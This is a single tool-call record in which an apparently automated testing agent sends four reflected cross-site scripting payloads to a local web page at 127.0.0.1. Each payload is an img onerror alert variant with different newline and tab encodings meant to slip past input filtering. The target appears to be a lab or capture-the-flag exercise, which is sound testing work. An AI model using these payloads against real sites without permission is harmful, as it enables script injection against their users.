# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":4096,"max-requests":10,"url":"http://127.0.0.1:33079/page{{params(q)}}","variables":{"q":["?name=%3Cimg/src=x/onerror=alert('XSS')%0A%0A//","?name=%3Cimg/src=x/onerror=alert('XSS')%09%09//","?name=%3Cimg/src=x/onerror=alert('XSS')%0A%0A","?name=%3Cimg/src=x/onerror=alert('XSS')//%0A%0A%20"]}},"identifier":"http_newline_variants"}
```

